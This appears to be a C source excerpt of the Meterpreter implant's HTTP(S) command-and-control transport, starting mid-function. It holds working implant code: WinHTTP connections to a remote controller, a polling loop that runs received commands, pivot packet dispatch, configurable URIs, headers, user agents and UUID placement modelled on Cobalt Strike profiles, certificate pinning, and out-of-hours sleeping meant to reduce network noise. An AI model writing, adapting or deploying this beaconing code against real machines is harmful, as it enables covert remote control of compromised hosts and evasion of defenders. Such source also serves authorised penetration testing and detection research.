		dprintf("[HTTP] Session GUIDs match (or packet guid is null), decrypting packet");
		result = decrypt_packet(remote, packet, packetData, packetDataSize);
	}
	else
	{
		dprintf("[HTTP] Session GUIDs don't match, looking for a pivot");
		PivotContext* pivotCtx = pivot_tree_find(remote->pivot_sessions, header.session_guid);
		if (pivotCtx != NULL)
		{
			dprintf("[HTTP] Pivot found, dispatching packet on a thread (to avoid main thread blocking)");
			result = pivot_packet_dispatch(pivotCtx, packetData, packetDataSize);

			if (result == ERROR_SUCCESS)
			{
				// mark this packet buffer as NULL as the thread will clean it up
				if (!freePacketData)
				{
					body = NULL;
				}
				packetData = NULL;
				*packet = NULL;
			}
		}
		else
		{
			dprintf("[HTTP] Session GUIDs don't match, can't find pivot!");
		}
	}

out:

	dprintf("[HTTP] Cleaning up");
	if (freePacketData)
	{
		SAFE_FREE(packetData);
	}
	SAFE_FREE(body);
	if (hReq)
	{
		ctx->close_req(hReq);
	}

	if (remoteLockHeld)
	{
		lock_release(remote->lock);
	}

	dprintf("[HTTP] Packet receive finished");

	return result;
}

/*!
 * @brief Initialise a connection to a remote web server using WinHTTP.
 * @param ctx Pointer to the current \c HttpTransportContext.
 * @param conn Pointer to the \c HttpConnection config.
 * @param host Name of the host to connect to.
 * @param port Port number to connect on.
 * @return Indication of success or failure.
 */
static DWORD server_init_connection(HttpTransportContext* ctx, HttpConnection* conn, PWSTR host, INTERNET_PORT port)
{
	// configure proxy
	dprintf("[DISPATCH] Configuring with proxy: %S", ctx->proxy);
	PWSTR userAgent = conn->options.ua ? conn->options.ua : ctx->default_options.ua;

	if (ctx->proxy)
	{
		dprintf("[DISPATCH] Configuring with proxy: %S", ctx->proxy);
		conn->internet = met_api->win_api.winhttp.WinHttpOpen(userAgent, WINHTTP_ACCESS_TYPE_NAMED_PROXY, ctx->proxy, WINHTTP_NO_PROXY_BYPASS, 0);
	}
	else
	{
		conn->internet = met_api->win_api.winhttp.WinHttpOpen(userAgent, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
	}

	if (!conn->internet)
	{
		dprintf("[DISPATCH] Failed WinHttpOpen: %d", GetLastError());
		return GetLastError();
	}

	dprintf("[DISPATCH] Configured hInternet: 0x%.8x", conn->internet);


	// Allocate the connection handle
	conn->connection = met_api->win_api.winhttp.WinHttpConnect(conn->internet, host, port, 0);
	if (!conn->connection)
	{
		dprintf("[DISPATCH] Failed WinHttpConnect: %d", GetLastError());
		return GetLastError();
	}

	dprintf("[DISPATCH] Configured hConnection: 0x%.8x", conn->connection);

	return ERROR_SUCCESS;
}

/*!
 * @brief Initialise the HTTP(S) connection.
 * @param transport Pointer to the transport instance.
 * @return Indication of success or failure.
 */
static DWORD server_init_winhttp(Transport* transport)
{
	dprintf("[WINHTTP] Initialising ...");

	URL_COMPONENTS bits;
	wchar_t tmpHostName[URL_SIZE];
	wchar_t tmpUrlPath[URL_SIZE];
	HttpTransportContext* ctx = (HttpTransportContext*)transport->ctx;

	// The InternetCrackUrl method was poorly designed...
	ZeroMemory(tmpHostName, sizeof(tmpHostName));
	ZeroMemory(tmpUrlPath, sizeof(tmpUrlPath));

	ZeroMemory(&bits, sizeof(bits));
	bits.dwStructSize = sizeof(bits);

	bits.dwHostNameLength = URL_SIZE - 1;
	bits.lpszHostName = tmpHostName;

	bits.dwUrlPathLength = URL_SIZE - 1;
	bits.lpszUrlPath = tmpUrlPath;

	dprintf("[DISPATCH] About to crack URL: %S", transport->url);
	met_api->win_api.winhttp.WinHttpCrackUrl(transport->url, 0, 0, &bits);

	http_options_set_single_uri(&ctx->default_options, tmpUrlPath);

	dprintf("[DISPATCH] Configured URI: %S", tmpUrlPath);
	dprintf("[DISPATCH] Host: %S Port: %u", tmpHostName, bits.nPort);

	DWORD result = server_init_connection(ctx, &ctx->get_connection, tmpHostName, bits.nPort);
	result = server_init_connection(ctx, &ctx->post_connection, tmpHostName, bits.nPort) && result;

	transport->comms_last_packet = current_unix_timestamp();

	return result;
}

/*!
 * @brief Close off any connection resource handles.
 * @param ctx Pointer ot the current \c HttpTransportContext.
 * @param conn Pointer ot the current \c HttpConnection.
 * @return Indication of success or failure.
 */
static void close_connection(HttpTransportContext* ctx, HttpConnection* conn)
{
	if (conn != NULL)
	{
		if (conn->connection != NULL)
		{
			ctx->close_req(conn->connection);
			conn->connection = NULL;
		}
		if (conn->internet != NULL)
		{
			ctx->close_req(conn->internet);
			conn->internet = NULL;
		}
	}
}

/*!
 * @brief Deinitialise the HTTP(S) connection.
 * @param transport Pointer to the current \c Transport instance with the HTTP(S) transport details wired in.
 * @return Indication of success or failure.
 */
static DWORD server_deinit_http(Transport* transport)
{
	HttpTransportContext* ctx = (HttpTransportContext*)transport->ctx;

	dprintf("[HTTP] Deinitialising ...");

	async_http_response_queue_stop(ctx, FALSE);
	close_connection(ctx, &ctx->get_connection);
	close_connection(ctx, &ctx->post_connection);

	// have we had issues that require us to move?
	if (ctx->move_to_wininet)
	{
		// yes, so switch on over.
		transport_move_to_wininet(transport);
		ctx->move_to_wininet = FALSE;
	}

	return TRUE;
}

/*!
 * @brief The servers main dispatch loop for incoming requests using HTTP(S).
 * @param remote Pointer to the remote endpoint for this server connection.
 * @param dispatchThread Pointer to the main dispatch thread.
 * @returns Indication of success or failure.
 */
static DWORD server_dispatch_http(Remote* remote, THREAD* dispatchThread)
{
	BOOL running = TRUE;
	LONG result = ERROR_SUCCESS;
	Packet* packet = NULL;
	THREAD* cpt = NULL;
	DWORD ecount = 0;
	DWORD delay = 0;
	Transport* transport = remote->transport;
	HttpTransportContext* ctx = (HttpTransportContext*)transport->ctx;

	// Both WinHTTP and WinINET enter here after reconnecting the transport.
	lock_acquire(ctx->async_response_queue->lock);
	ctx->async_response_stopping = FALSE;
	lock_release(ctx->async_response_queue->lock);

	while (running)
	{
		if (transport->timeouts.comms != 0 && transport->comms_last_packet + transport->timeouts.comms < current_unix_timestamp())
		{
			dprintf("[DISPATCH] Shutting down server due to communication timeout");
			break;
		}

		if (remote->sess_expiry_end != 0 && remote->sess_expiry_end < current_unix_timestamp())
		{
			dprintf("[DISPATCH] Shutting down server due to hardcoded expiration time");
			dprintf("Timestamp: %u  Expiration: %u", current_unix_timestamp(), remote->sess_expiry_end);
			break;
		}

		if (event_poll(dispatchThread->sigterm, 0))
		{
			dprintf("[DISPATCH] server dispatch thread signaled to terminate...");
			break;
		}

		// Async mode: wait until inside business hours before polling
		if (ctx->async_mode && !async_lease_is_active(ctx) && !async_in_work_hours(ctx))
		{
			dprintf("[DISPATCH] Outside business hours, sleeping 60s before re-check");
			if (ctx->async_wake_event)
			{
				WaitForSingleObject(ctx->async_wake_event, 60000);
			}
			else
			{
				Sleep(60000);
			}
			// Keep comms timestamp fresh so the timeout check doesn't
			// kill the transport during intentional out-of-hours sleep
			transport->comms_last_packet = current_unix_timestamp();
			continue;
		}

		dprintf("[DISPATCH] Reading data from the remote side...");
		result = packet_receive_http(remote, &packet);

		if (result != ERROR_SUCCESS)
		{
			// Update the timestamp for empty replies
			if (result == ERROR_EMPTY)
			{
				transport->comms_last_packet = current_unix_timestamp();

				// In async mode, sleep for the configured poll interval on empty responses
				if (ctx->async_mode && ctx->async_poll_interval > 0)
				{
					DWORD asyncDelay = async_calculate_sleep_ms(ctx);
					dprintf("[DISPATCH] Async mode: no commands, sleeping for %ums", asyncDelay);
					if (ctx->async_wake_event)
					{
						WaitForSingleObject(ctx->async_wake_event, asyncDelay);
					}
					else
					{
						Sleep(asyncDelay);
					}
					// Refresh timestamp so comms timeout doesn't fire after the async sleep
					transport->comms_last_packet = current_unix_timestamp();
					continue;
				}
			}
			else if (result == ERROR_WINHTTP_CANNOT_CONNECT)
			{
				dprintf("[DISPATCH] Failed to work correctly with WinHTTP, moving over to WinINET");
				// next we need to indicate that we need to do a switch to wininet when we terminate
				ctx->move_to_wininet = TRUE;

				// and pretend to do a transport switch, to ourselves!
				remote->next_transport = remote->transport;
				result = ERROR_SUCCESS;
				break;
			}
			else if (result == ERROR_WINHTTP_SECURE_INVALID_CERT)
			{
				// This means that the certificate validation failed, and so
				// we don't trust who we're connecting with, so we need to move
				// on to another transport.
				// If we're the only transport, then we should wait for the allotted
				// time before trying again. Otherwise, we can just switch immediately.
				// This avoids spinning the process and making way too many requests
				// in a short period of time (ie. avoiding noise).
				if (remote->transport == remote->transport->next_transport)
				{
					remote->next_transport_wait = remote->transport->timeouts.retry_wait;
				}

				break;
			}
			else if (result == ERROR_BAD_CONFIGURATION)
			{
				// something went wrong with WinINET so break.
				break;
			}

			delay = 10 * ecount;
			if (ecount >= 10)
			{
				delay *= 10;
			}

			ecount++;

			dprintf("[DISPATCH] no pending packets, sleeping for %dms...", min(10000, delay));
			met_api->win_api.kernel32.Sleep(min(10000, delay));
		}
		else
		{
			transport->comms_last_packet = current_unix_timestamp();

			// Reset the empty count when we receive a packet
			ecount = 0;

			dprintf("[DISPATCH] Returned result: %d", result);

			if (packet != NULL)
			{
				running = command_handle(remote, packet);
				dprintf("[DISPATCH] command_process result: %s", (running ? "continue" : "stop"));
			}
			else
			{
				dprintf("[DISPATCH] Packet was NULL, this indicates that it was a pivot packet");
			}

			// In async mode, do NOT sleep after handling a command — immediately
			// poll again to drain any remaining queued commands. The sleep only
			// happens on empty responses (no commands available).
		}
	}

	return result;
}

/*!
 * @brief Destroy any configured HTTP options for the given request.
 * @param options Pointer to the \c HttpRequestOptions to clean up.
 */
static void destroy_options(HttpRequestOptions* options)
{
	SAFE_FREE(options->ua);
	http_options_free_uris(options);
	SAFE_FREE(options->headers);
	SAFE_FREE(options->payload_prefix);
	SAFE_FREE(options->payload_suffix);
	SAFE_FREE(options->uuid_prefix);
	SAFE_FREE(options->uuid_suffix);
	SAFE_FREE(options->uuid_cookie);
	SAFE_FREE(options->uuid_header);
	SAFE_FREE(options->uuid_get);
}

/*!
 * @brief Release an HTTP context after its transport and admitted commands have finished.
 * @param ctx Pointer to the HTTP(S) context to release.
 */
static VOID http_context_free(HttpTransportContext* ctx)
{
	if (ctx->async_response_wake_event != NULL)
	{
		event_destroy(ctx->async_response_wake_event);
	}
	list_destroy(ctx->async_response_queue);
	lock_destroy(ctx->async_response_send_lock);
	if (ctx->async_wake_event != NULL)
	{
		met_api->win_api.kernel32.SetEvent(ctx->async_wake_event);
		met_api->win_api.kernel32.CloseHandle(ctx->async_wake_event);
	}

	SAFE_FREE(ctx->cert_hash);
	SAFE_FREE(ctx->proxy);
	SAFE_FREE(ctx->proxy_pass);
	SAFE_FREE(ctx->proxy_user);
	SAFE_FREE(ctx->uuid);

	destroy_options(&ctx->post_connection.options);
	destroy_options(&ctx->get_connection.options);
	destroy_options(&ctx->default_options);

	if (ctx->proxy_for_url)
	{
		WINHTTP_PROXY_INFO* proxyInfo = (WINHTTP_PROXY_INFO*)ctx->proxy_for_url;
		if (proxyInfo->lpszProxy)
		{
			met_api->win_api.kernel32.GlobalFree(proxyInfo->lpszProxy);
		}
		if (proxyInfo->lpszProxyBypass)
		{
			met_api->win_api.kernel32.GlobalFree(proxyInfo->lpszProxyBypass);
		}
	}
	SAFE_FREE(ctx->proxy_for_url);
	free(ctx);
}

static void transport_destroy_http(Transport* transport)
{
	if (transport && (transport->type & METERPRETER_TRANSPORT_HTTP))
	{
		HttpTransportContext* ctx = (HttpTransportContext*)transport->ctx;

		dprintf("[TRANS HTTP] Destroying http transport for url %S", transport->url);

		if (ctx)
		{
			async_http_response_queue_stop(ctx, FALSE);
			lock_acquire(ctx->async_response_queue->lock);
			ctx->async_response_destroying = TRUE;
			BOOL destroy = ctx->async_active_commands == 0;
			lock_release(ctx->async_response_queue->lock);
			if (destroy)
			{
				http_context_free(ctx);
			}
		}
		SAFE_FREE(transport->url);
		SAFE_FREE(transport);
	}
}

/*!
 * @brief Write the given set of request options to the given TLV packet.
 * @param optionsPacket Pointer to the \c Packet to write all the TLV data to.
 * @param sourceOptions Pointer to the \c HttpRequestOptions that needs to be written.
 * @returns Indication of success or failure.
 */
BOOL set_http_options_to_tlv(Packet* optionsPacket, HttpRequestOptions* sourceOptions)
{
	if (sourceOptions->encode_flags_inbound != 0)
	{
		packet_add_tlv_uint(optionsPacket, TLV_TYPE_C2_ENC_INBOUND, sourceOptions->encode_flags_inbound);
	}
	if (sourceOptions->encode_flags_outbound != 0)
	{
		packet_add_tlv_uint(optionsPacket, TLV_TYPE_C2_ENC_OUTBOUND, sourceOptions->encode_flags_outbound);
	}
	if (sourceOptions->encode_flags_uuid != 0)
	{
		packet_add_tlv_uint(optionsPacket, TLV_TYPE_C2_ENC_UUID, sourceOptions->encode_flags_uuid);
	}
	if (sourceOptions->uuid_prefix != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UUID_PREFIX, sourceOptions->uuid_prefix);
	}
	if (sourceOptions->uuid_suffix != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UUID_SUFFIX, sourceOptions->uuid_suffix);
	}
	if (sourceOptions->headers != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_HEADERS, sourceOptions->headers);
	}
	if (sourceOptions->payload_prefix != NULL && sourceOptions->payload_prefix_size > 0)
	{
		packet_add_tlv_raw(optionsPacket, TLV_TYPE_C2_PREFIX, sourceOptions->payload_prefix, sourceOptions->payload_prefix_size);
	}
	if (sourceOptions->payload_prefix_skip > 0)
	{
		packet_add_tlv_uint(optionsPacket, TLV_TYPE_C2_PREFIX_SKIP, sourceOptions->payload_prefix_skip);
	}
	if (sourceOptions->payload_suffix_skip > 0)
	{
		packet_add_tlv_uint(optionsPacket, TLV_TYPE_C2_SUFFIX_SKIP, sourceOptions->payload_suffix_skip);
	}
	if (sourceOptions->payload_suffix != NULL && sourceOptions->payload_suffix_size > 0)
	{
		packet_add_tlv_raw(optionsPacket, TLV_TYPE_C2_SUFFIX, sourceOptions->payload_suffix, sourceOptions->payload_suffix_size);
	}
	if (sourceOptions->ua != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UA, sourceOptions->ua);
	}
	for (UINT i = 0; i < sourceOptions->uri_count; ++i)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_URI, sourceOptions->uris[i]);
	}
	if (sourceOptions->uuid_cookie != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UUID_COOKIE, sourceOptions->uuid_cookie);
	}
	if (sourceOptions->uuid_get != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UUID_GET, sourceOptions->uuid_get);
	}
	if (sourceOptions->uuid_header != NULL)
	{
		packet_add_tlv_wstring(optionsPacket, TLV_TYPE_C2_UUID_HEADER, sourceOptions->uuid_header);
	}

	return TRUE;
}

/*!
 * @brief Serialize the current transport to the given C2 packet.
 * @param transport Pointer to the current \c Transport.
 * @param c2Packet Pointer to the \c Packet to write all the TLV data to.
 */
void transport_write_http_config(Transport* transport, Packet* c2Packet)
{
	if (transport->type == METERPRETER_TRANSPORT_HTTP || transport->type == METERPRETER_TRANSPORT_HTTPS)
	{
		packet_add_tlv_wstring(c2Packet, TLV_TYPE_C2_URL, transport->url);
		packet_add_tlv_uint(c2Packet, TLV_TYPE_C2_COMM_TIMEOUT, transport->timeouts.comms);
		packet_add_tlv_uint(c2Packet, TLV_TYPE_C2_RETRY_WAIT, transport->timeouts.retry_wait);
		packet_add_tlv_uint(c2Packet, TLV_TYPE_C2_RETRY_TOTAL, transport->timeouts.retry_total);

		HttpTransportContext* ctx = (HttpTransportContext*)transport->ctx;
		packet_add_tlv_wstring(c2Packet, TLV_TYPE_C2_UUID, ctx->uuid);

		set_http_options_to_tlv(c2Packet, &ctx->default_options);

		Packet* getOptionsPacket = packet_create_group();
		set_http_options_to_tlv(getOptionsPacket, &ctx->get_connection.options);
		packet_add_group(c2Packet, TLV_TYPE_C2_GET, getOptionsPacket);

		Packet* postOptionsPacket = packet_create_group();
		set_http_options_to_tlv(postOptionsPacket, &ctx->post_connection.options);
		packet_add_group(c2Packet, TLV_TYPE_C2_POST, postOptionsPacket);

		if (ctx->proxy)
		{
			packet_add_tlv_wstring(c2Packet, TLV_TYPE_C2_PROXY_URL, ctx->proxy);
		}
		if (ctx->proxy_user)
		{
			packet_add_tlv_wstring(c2Packet, TLV_TYPE_C2_PROXY_USER, ctx->proxy_user);
		}
		if (ctx->proxy_pass)
		{
			packet_add_tlv_wstring(c2Packet, TLV_TYPE_C2_PROXY_PASS, ctx->proxy_pass);
		}
		if (ctx->cert_hash)
		{
			packet_add_tlv_raw(c2Packet, TLV_TYPE_C2_CERT_HASH, ctx->cert_hash, CERT_HASH_SIZE);
		}
	}
}

/*!
 * @brief Read HTTP configuration options from a TLV packet.
 * @param packet Pointer to the \c Packet containing the TLV data.
 * @param optionsTlv Pointer to the \c Tlv group to read the options from.
 * @param targetOptions Pointer to the \c HttpRequestOptions instance to populate.
 * @returns Indication of success or failure.
 */
BOOL get_http_options_from_tlv(Packet* packet, Tlv* optionsTlv, HttpRequestOptions* targetOptions)
{
	DWORD payloadSize = 0;

	targetOptions->encode_flags_inbound = packet_get_tlv_group_entry_value_uint(packet, optionsTlv, TLV_TYPE_C2_ENC_INBOUND);
	targetOptions->encode_flags_outbound = packet_get_tlv_group_entry_value_uint(packet, optionsTlv, TLV_TYPE_C2_ENC_OUTBOUND);
	targetOptions->encode_flags_uuid = packet_get_tlv_group_entry_value_uint(packet, optionsTlv, TLV_TYPE_C2_ENC_UUID);
	targetOptions->uuid_prefix = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UUID_PREFIX, NULL);
	targetOptions->uuid_suffix = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UUID_SUFFIX, NULL);
	targetOptions->headers = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_HEADERS, NULL);
	targetOptions->payload_prefix = packet_get_tlv_group_entry_value_raw_copy(packet, optionsTlv, TLV_TYPE_C2_PREFIX, &payloadSize);
	targetOptions->payload_prefix_size = payloadSize;
	targetOptions->payload_prefix_skip = packet_get_tlv_group_entry_value_uint(packet, optionsTlv, TLV_TYPE_C2_PREFIX_SKIP);
	targetOptions->payload_suffix = packet_get_tlv_group_entry_value_raw_copy(packet, optionsTlv, TLV_TYPE_C2_SUFFIX, &payloadSize);
	targetOptions->payload_suffix_size = payloadSize;
	targetOptions->payload_suffix_skip = packet_get_tlv_group_entry_value_uint(packet, optionsTlv, TLV_TYPE_C2_SUFFIX_SKIP);
	targetOptions->ua = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UA, NULL);
	// A profile's `set uri` may list several candidate URIs, emitted as
	// repeated TLV_TYPE_C2_URI values. Collect them all; generate_uri picks
	// one at random per request (Cobalt Strike semantics).
	Tlv uriEntry;
	DWORD uriIndex = 0;
	while (packet_get_tlv_group_entry_n(packet, optionsTlv, uriIndex, TLV_TYPE_C2_URI, &uriEntry) == ERROR_SUCCESS)
	{
		PCHAR narrow = (PCHAR)uriEntry.buffer;
		size_t wlen = mbstowcs(NULL, narrow, 0) + 1;
		PWSTR wide = (PWSTR)calloc(wlen, sizeof(wchar_t));
		if (wide == NULL)
		{
			break;
		}
		mbstowcs(wide, narrow, wlen);

		PWSTR* grown = (PWSTR*)realloc(targetOptions->uris, sizeof(PWSTR) * (targetOptions->uri_count + 1));
		if (grown == NULL)
		{
			free(wide);
			break;
		}
		targetOptions->uris = grown;
		targetOptions->uris[targetOptions->uri_count] = wide;
		targetOptions->uri_count++;
		uriIndex++;
	}
	targetOptions->uuid_cookie = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UUID_COOKIE, NULL);
	targetOptions->uuid_get = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UUID_GET, NULL);
	targetOptions->uuid_header = packet_get_tlv_group_entry_value_wstring(packet, optionsTlv, TLV_TYPE_C2_UUID_HEADER, NULL);

	return TRUE;
}

/*!
 * @brief Read HTTP request configuration options from a TLV packet.
 * @param packet Pointer to the \c Packet containing the TLV data.
 * @param c2Tlv Pointer to the \c Tlv that contains the options TLV data
 * @param tlvType Identifies the TLV group type that contains the options to read.
 * @param targetOptions Pointer to the \c HttpRequestOptions instance to populate.
 * @returns Indication of success or failure.
 */
BOOL get_http_options_from_config(Packet* packet, Tlv* c2Tlv, UINT tlvType, HttpRequestOptions* targetOptions)
{
	Tlv optionsTlv = { 0 };
	if (packet_get_tlv_group_entry(packet, c2Tlv, tlvType, &optionsTlv) == ERROR_SUCCESS)
	{
		return get_http_options_from_tlv(packet, &optionsTlv, targetOptions);
	}
	return FALSE;
}

static void debug_print_http_options(PSTR type, HttpRequestOptions* options)
{
	dprintf("[HTTP OPTION] - %s - Encode Flags Inbound: 0x%x", type, options->encode_flags_inbound);
	dprintf("[HTTP OPTION] - %s - Encode Flags Outbound: 0x%x", type, options->encode_flags_outbound);
	dprintf("[HTTP OPTION] - %s - Encode Flags UUID: 0x%x", type, options->encode_flags_uuid);
	dprintf("[HTTP OPTION] - %s - UUID Prefix: %S", type, options->uuid_prefix);
	dprintf("[HTTP OPTION] - %s - UUID Suffix: %S", type, options->uuid_suffix);
	dprintf("[HTTP OPTION] - %s - Headers: %S", type, options->headers);
	dprintf("[HTTP OPTION] - %s - Payload Prefix Size: %u", type, options->payload_prefix_size);
	dprintf("[HTTP OPTION] - %s - Payload Prefix: %s", type, options->payload_prefix);
	dprintf("[HTTP OPTION] - %s - Payload Suffix Size: %u", type, options->payload_suffix_size);
	dprintf("[HTTP OPTION] - %s - Payload Suffix: %s", type, options->payload_suffix);
	dprintf("[HTTP OPTION] - %s - Prefix Skip: %u", type, options->payload_prefix_skip);
	dprintf("[HTTP OPTION] - %s - Suffix Skip: %u", type, options->payload_suffix_skip);
	dprintf("[HTTP OPTION] - %s - URI count: %u", type, options->uri_count);
	for (UINT i = 0; i < options->uri_count; ++i)
	{
		dprintf("[HTTP OPTION] - %s - URI[%u]: %S", type, i, options->uris[i]);
	}
	dprintf("[HTTP OPTION] - %s - UUID Cookie: %S", type, options->uuid_cookie);
	dprintf("[HTTP OPTION] - %s - UUID Get: %S", type, options->uuid_get);
	dprintf("[HTTP OPTION] - %s - UUID Header: %S", type, options->uuid_header);
	dprintf("[HTTP OPTION] - %s - User Agent: %S", type, options->ua);
}

/*!
 * @brief Create an HTTP(S) transport from the given settings.
 * @param config Pointer to the HTTP configuration block.
 * @param size Pointer to the size of the parsed config block.
 * @param config Pointer to the HTTP configuration block.
 * @return Pointer to the newly configured/created HTTP(S) transport instance.
 */
Transport* transport_create_http(Packet* packet, Tlv* c2Tlv)
{
	Transport* transport = (Transport*)calloc(1, sizeof(Transport));
	HttpTransportContext* ctx = (HttpTransportContext*)calloc(1, sizeof(HttpTransportContext));

	PWSTR url = packet_get_tlv_group_entry_value_wstring(packet, c2Tlv, TLV_TYPE_C2_URL, NULL);

	if (transport == NULL || ctx == NULL)
	{
		SAFE_FREE(transport);
		SAFE_FREE(ctx);
		SAFE_FREE(url);
		return NULL;
	}
	// The lock exists before any command can retain the context and survives worker restarts.
	ctx->async_response_queue = list_create();
	ctx->async_response_send_lock = lock_create();
	if (ctx->async_response_queue == NULL || ctx->async_response_send_lock == NULL || ctx->async_response_send_lock->handle == NULL)
	{
		list_destroy(ctx->async_response_queue);
		lock_destroy(ctx->async_response_send_lock);
		free(transport);
		free(ctx);
		SAFE_FREE(url);
		return NULL;
	}

	dprintf("[TRANS HTTP] Creating http transport for url %S", url);

	ctx->uuid = packet_get_tlv_group_entry_value_wstring(packet, c2Tlv, TLV_TYPE_C2_UUID, NULL);
	dprintf("[TRANS HTTP] Given UUID: %S", ctx->uuid);
	if (ctx->uuid == NULL)
	{
		// given no UUID, so pull it out of the URL
		PWCHAR queryString = wcschr(url, L'?');
		PWSTR uriEnd = (queryString ? queryString : url + wcslen(url)) - 1;
		dprintf("[TRANS HTTP] Uri End: %C %S", *uriEnd, uriEnd);
		if (*uriEnd == L'/')
		{
			--uriEnd;
		}
		dprintf("[TRANS HTTP] Uri End Now: %C %S", *uriEnd, uriEnd);
		PWSTR uriStart = uriEnd - 1;
		while (*(uriStart - 1) != L'/')
		{
			--uriStart;
		}
		dprintf("[TRANS HTTP] Uri Start: %S", uriStart);

		size_t uriLen = uriEnd - uriStart + 1;
		dprintf("[TRANS HTTP] UUID uri length: %u", uriLen);
		size_t uriSize = uriLen + 1;

		ctx->uuid = (PWSTR)calloc(sizeof(wchar_t), uriSize);
		wcsncpy_s(ctx->uuid, uriSize, uriStart, uriLen);
		dprintf("[TRANS HTTP] Calculated UUID: %S", ctx->uuid);

		// terminate the existing URI
		*uriStart = 0;
		dprintf("[TRANS HTTP] Adjusted URL 1: %S", url);
		if (queryString)
		{
			// copy over the query string if it's there
			wcscpy_s(uriStart, wcslen(queryString), queryString);
		}
		dprintf("[TRANS HTTP] Adjusted URL 2: %S", url);
	}

	ctx->proxy = packet_get_tlv_group_entry_value_wstring(packet, c2Tlv, TLV_TYPE_C2_PROXY_URL, NULL);
	dprintf("[TRANS HTTP] Given proxy: %S", ctx->proxy);

	ctx->proxy_user = packet_get_tlv_group_entry_value_wstring(packet, c2Tlv, TLV_TYPE_C2_PROXY_USER, NULL);
	dprintf("[TRANS HTTP] Given proxy user: %S", ctx->proxy_user);

	ctx->proxy_pass = packet_get_tlv_group_entry_value_wstring(packet, c2Tlv, TLV_TYPE_C2_PROXY_PASS, NULL);
	dprintf("[TRANS HTTP] Given proxy pass: %S", ctx->proxy_pass);
	ctx->ssl = wcsncmp(url, L"https", 5) == 0;

	// only apply the cert hash if we're given one and it's not the global value
	LPBYTE certHash = packet_get_tlv_group_entry_value_raw(packet, c2Tlv, TLV_TYPE_C2_CERT_HASH, NULL);
	if (certHash != NULL)
	{
		dprintf("[SERVER] Received HTTPS Hash: %02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x%02x",
			certHash[0], certHash[1], certHash[2], certHash[3],
			certHash[4], certHash[5], certHash[6], certHash[7],
			certHash[8], certHash[9], certHash[10], certHash[11],
			certHash[12], certHash[13], certHash[14], certHash[15],
			certHash[16], certHash[17], certHash[18], certHash[19]);

		unsigned char emptyHash[CERT_HASH_SIZE] = { 0 };
		if (memcmp(certHash, emptyHash, CERT_HASH_SIZE))
		{
			ctx->cert_hash = (PBYTE)calloc(1, CERT_HASH_SIZE);
			memcpy_s(ctx->cert_hash, CERT_HASH_SIZE, certHash, CERT_HASH_SIZE);
		}
	}

	// default http parameters/options
	get_http_options_from_tlv(packet, c2Tlv, &ctx->default_options);

	// now do the GET/POST specific stuff
	get_http_options_from_config(packet, c2Tlv, TLV_TYPE_C2_GET, &ctx->get_connection.options);
	get_http_options_from_config(packet, c2Tlv, TLV_TYPE_C2_POST, &ctx->post_connection.options);

	ctx->create_req = get_request_winhttp;
	ctx->send_req = send_request_winhttp;
	ctx->close_req = close_request_winhttp;
	ctx->validate_response = validate_response_winhttp;
	ctx->receive_response = receive_response_winhttp;
	ctx->read_response = read_response_winhttp;

	transport->timeouts.comms = packet_get_tlv_group_entry_value_uint(packet, c2Tlv, TLV_TYPE_C2_COMM_TIMEOUT);
	transport->timeouts.retry_total = packet_get_tlv_group_entry_value_uint(packet, c2Tlv, TLV_TYPE_C2_RETRY_TOTAL);
	transport->timeouts.retry_wait = packet_get_tlv_group_entry_value_uint(packet, c2Tlv, TLV_TYPE_C2_RETRY_WAIT);

	transport->type = ctx->ssl ? METERPRETER_TRANSPORT_HTTPS : METERPRETER_TRANSPORT_HTTP;
	ctx->url = transport->url = url;
	transport->packet_transmit = packet_transmit_http;
	transport->server_dispatch = server_dispatch_http;
	transport->transport_init = server_init_winhttp;
	transport->transport_deinit = server_deinit_http;
	transport->transport_destroy = transport_destroy_http;
	transport->ctx = ctx;
	transport->comms_last_packet = current_unix_timestamp();
	transport->write_config = transport_write_http_config;

	DBG_PRINT_OPTIONS("Default", &ctx->default_options);
	DBG_PRINT_OPTIONS("GET", &ctx->get_connection.options);
	DBG_PRINT_OPTIONS("POST", &ctx->post_connection.options);

	return transport;
}
